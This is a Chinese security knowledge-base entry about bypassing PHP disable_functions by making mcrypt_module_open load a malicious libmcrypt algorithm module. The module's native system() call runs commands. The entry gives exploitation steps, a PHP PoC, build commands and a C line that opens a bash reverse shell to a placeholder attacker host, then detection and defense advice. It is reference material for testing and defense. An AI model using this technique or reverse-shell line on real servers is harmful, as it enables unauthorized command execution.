---
id: web-php-rce-disable-functions-mcrypt-module-open-shared-lib
title: PHP disable_functions 绕过：mcrypt_module_open 指定目录经 libltdl 动态加载自定义加密算法 .la/.so，native 代码直接调 libc system 执行命令
type: scenario
domain: web
path: web/php/rce
technique: php-disable-functions-mcrypt-module-open-shared-lib
tags:
- php
- disable-functions
- mcrypt
- libmcrypt
- shared-library
- dynamic-loading
- ltdl
- rce
- bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1538
  verified_at: '2026-12-22T16:05:09+08:00'
  notes: 已对照原文核对：mcrypt_module_open 动态加载 .la/.so 的源码结论、--enable-dynamic-loading 前提与 PoC 同原文一致；回连地址已占位；与 LD_PRELOAD/GCONV_PATH 等既有卡边界成立；未执行 PoC
url: /docs/web/php/rce/web-php-rce-disable-functions-mcrypt-module-open-shared-lib/
draft: false
kb_aliases:
- mcrypt_module_open 加载 so
- mcrypt 动态加载绕过 disable_functions
- libmcrypt lt_dlopenext 加载自定义算法
- PHP mcrypt 扩展目录加载 .so
- mcrypt 算法目录 代码执行
- PHP 扩展模块动态加载 RCE
---

## 一句话结论

PHP 用 `disable_functions` 禁掉了 `exec/system/passthru/popen/proc_open/shell_exec` 等函数、但没禁 mcrypt 扩展的 `mcrypt_module_open` 时，只要目标 libmcrypt 在编译时开启了动态加载（`--enable-dynamic-loading`，即定义 `USE_LTDL`），调用 `mcrypt_module_open('<改名算法>.la', '<目录>', '<模式>', '')` 就会让 libmcrypt 经 libltdl 的 `lt_dlopenext` 从指定目录加载攻击者放置的 `.la`/`.so` 加密算法模块；模块里的 native 代码直接调用 libc 的 `system()`，不受 PHP 层 `disable_functions` 限制，从而绕过禁用函数执行系统命令。

## 原理

- `disable_functions` 只是在 PHP 函数表层把对应函数从函数表中禁用（调用会报函数已禁用），并不影响 PHP 扩展在 C 层直接调用 libc 的 `system()`/`execve()`。因此绕过思路是：找到一个能加载攻击者 native 代码的 PHP 扩展接口。
- mcrypt 扩展的 `mcrypt_module_open(algorithm, algorithm_directory, mode, mode_directory)` 允许指定算法/模式模块所在目录。libmcrypt 的 `mcrypt_module_open` 会调用 `mcrypt_dlopen`：若编译时定义了 `USE_LTDL`，它会对 `paths` 执行 `lt_dlsetsearchpath` 并调用 `lt_dlopenext(filename)` 从指定目录动态加载模块。
- 原文调试源码得到的两个关键坑：
  1. **算法名不能与内置算法重名**：`_mcrypt_search_symlist_lib` 会在编译期生成的预加载符号表 `mps[]` 里按算法名查找，命中则 `mcrypt_dlopen` 直接返回 `MCRYPT_INTERNAL_HANDLER`（`(void*)-1` 标志），改用系统 libmcrypt 内置实现，根本不会从指定目录加载；必须换一个内置符号表里不存在的算法名（原文把 `rijndael-256` 改名 `rjndael-256`，包括文件名与内容）。
  2. **必须同时提供 `.la` 与 `.so`，且算法参数写成 `xxx.la`**：`lt_dlopenext` 只在扩展名等于 `archive_ext`（`.la`）或 `shlib_ext`（未定义 `LTDL_SHLIB_EXT` 时不是 `.so`）时才走 `lt_dlopen`；libmcrypt 还要从 `.la` 的 `dlname=` 取出 `.so` 名（`handle->info.name`）再去 `lt_dlsym` 算法接口，所以目录中要放 `.la` 和 `.so` 两份，调用时算法名写 `rjndael-256.la`。
- **动态加载默认是关的**：libmcrypt 的 configure 中 `opt_enable_ltdl=no` 为默认，只有显式 `--enable-dynamic-loading` 才 `AC_DEFINE(USE_LTDL, 1)`；未定义 `USE_LTDL` 时 `lt_dlopenext(x)` 被 `libdefs.h` 宏定义为返回 0，动态加载不可用——这是本手法的核心前提（原文用 gdb 打印宏与 `lt_dlopenext()` 返回值 0 确认了这一点）。
- 加载成功后，PHP 调用 `mcrypt_generic_init`/`mcrypt_generic` 会进入模块的 `_mcrypt_encrypt` 等函数；原文在 `_mcrypt_encrypt` 里插入一行 `system("bash -c '...'")`，命令即以 PHP 进程权限执行（native 调用，绕开 `disable_functions`）。
- 原文作者自评：该姿势在实战环境下限制较多（需 libmcrypt 开启动态加载、需能写入 `.la`/`.so`、需改算法名），价值有限；原文演示环境为 PHP 5.4.34 + libmcrypt 2.5.8（属测试环境，不是受影响版本声明），并称「php 版本不限制」。

## 触发条件

- PHP 启用了 mcrypt 扩展（PHP 5.x / 7.0–7.1；7.1 起弃用、7.2 移除），且 `mcrypt_module_open` 未被列入 `disable_functions`；
- 目标 libmcrypt 以 `--enable-dynamic-loading` 编译（启用 libltdl；多数发行版默认不开启）；
- 攻击者能在目标文件系统写入 `.la` 与 `.so`（上传/写入原语），且该目录可被 PHP 进程读取；
- 攻击者能在 PHP 中调用 `mcrypt_module_open`（webshell、代码执行点等），并触发 `mcrypt_generic*` 进入被改写的模块函数。

## 利用步骤

1. 确认 PHP 有 mcrypt 扩展、`mcrypt_module_open` 可用，且 `disable_functions` 不含 `mcrypt_module_open`。
2. 确认 libmcrypt 是否支持动态加载（源码/configure 选项为 `--enable-dynamic-loading`；否则该手法不可用）。
3. 编译恶意 mcrypt 算法模块：取 libmcrypt 的算法源码（如 `modules/algorithms/rijndael-256.c`），把算法名改成一个内置符号表里没有的名字（如 `rjndael-256`），在 `_mcrypt_encrypt` 等函数中加入 native 命令执行代码（`system("...")`），编译出 `.so` 并保留同名 `.la`（其 `dlname` 指向改名后的 `.so`）。
4. 将 `.la` 与 `.so` 写入目标目录（如上传目录）。
5. 在 PHP 中调用 `mcrypt_module_open('rjndael-256.la', '/上传目录', 'ofb', '')`，再 `mcrypt_generic_init` / `mcrypt_generic` 触发模块函数，命令执行。

## PoC

PHP 侧（目标已把 `rjndael-256.la` 与 `rjndael-256.so` 写入 `/upload/`）：

```php
<?php
$td = mcrypt_module_open('rjndael-256.la', '/upload', 'ofb', '');
$iv = mcrypt_create_iv(mcrypt_enc_get_iv_size($td), MCRYPT_DEV_RANDOM);
$ks = mcrypt_enc_get_key_size($td);
$key = substr(md5('k'), 0, $ks);
mcrypt_generic_init($td, $key, $iv);
$encrypted = mcrypt_generic($td, 'x');   // 进入被改写的 _mcrypt_encrypt，native system() 执行
```

模块侧（在 libmcrypt 源码 `modules/algorithms/rjndael-256.c` 的 `_mcrypt_encrypt` 中加入，C 层直接调 libc）：

```c
#include <stdlib.h>
/* 在 _mcrypt_encrypt 函数体内 */
system("bash -c 'bash -i >& /dev/tcp/attacker.example/8888 0>&1'");
```

编译 libmcrypt 时需开启动态加载并生成调试信息：

```
./configure --disable-posix-threads --enable-dynamic-loading CFLAGS="-g3 -gdwarf-2 -O2"
make && make install
cp modules/algorithms/.libs/rjndael-256.* /upload/
```

说明：仅用于授权测试；示例域名/路径为占位。原文的 .so 修改与调用代码在截图中，本 PoC 按原文文字描述还原。

## 变体与关联

- disable_functions 的 LD_PRELOAD + mail() 绕过（同属「PHP 层禁用、native 层执行」思路）[[web-php-rce-disable-functions-ld-preload]]
- FFI 加载上传的 ELF 共享库、constructor 执行 [[web-php-rce-ffi-cdef-uploaded-shared-library-constructor]]
- FFI cdef 直接调 libc system 绕过禁用函数 [[web-php-rce-disable-functions-ffi-cdef-system]]
- error_log + 上传 .so + 共享库 constructor 绕过 [[web-php-rce-disable-functions-errorlog-sh-shared-lib-constructor]]
- 系统化发现 disable_functions 绕过函数的方法（ReflectionFunction/strace 找会起子进程的内置函数）[[code-analysis-vuln-discovery-php-disable-functions-bypass-auto-discovery]]
- 变体：php://filter 的 encryption 过滤器同样有指定算法/模式模块目录的参数（原文起点，但该过滤器最终也走 mcrypt 模块加载逻辑）

## 检测与防御

- 防御：`disable_functions` 里一并禁用 `mcrypt_module_open`（以及 `dl`、`ini_set` 等）；PHP 7.2 起 mcrypt 扩展已移除，优先升级；不要用 `--enable-dynamic-loading` 编译 libmcrypt；上传/可写目录禁止存放可被扩展加载的 `.so`/`.la`，并配合 `open_basedir` 限制。
- 检测：审计 `disable_functions` 是否遗漏 mcrypt 相关函数；文件系统监控 `.so`/`.la` 写入；PHP 日志/调用栈中出现 `mcrypt_module_open` 指定异常目录；排查以 `--enable-dynamic-loading` 编译的 libmcrypt。
- 修复思路：禁用函数列表只是 PHP 层缓解，应从扩展与库的编译选项、上传目录权限和升级（移除 mcrypt）入手。
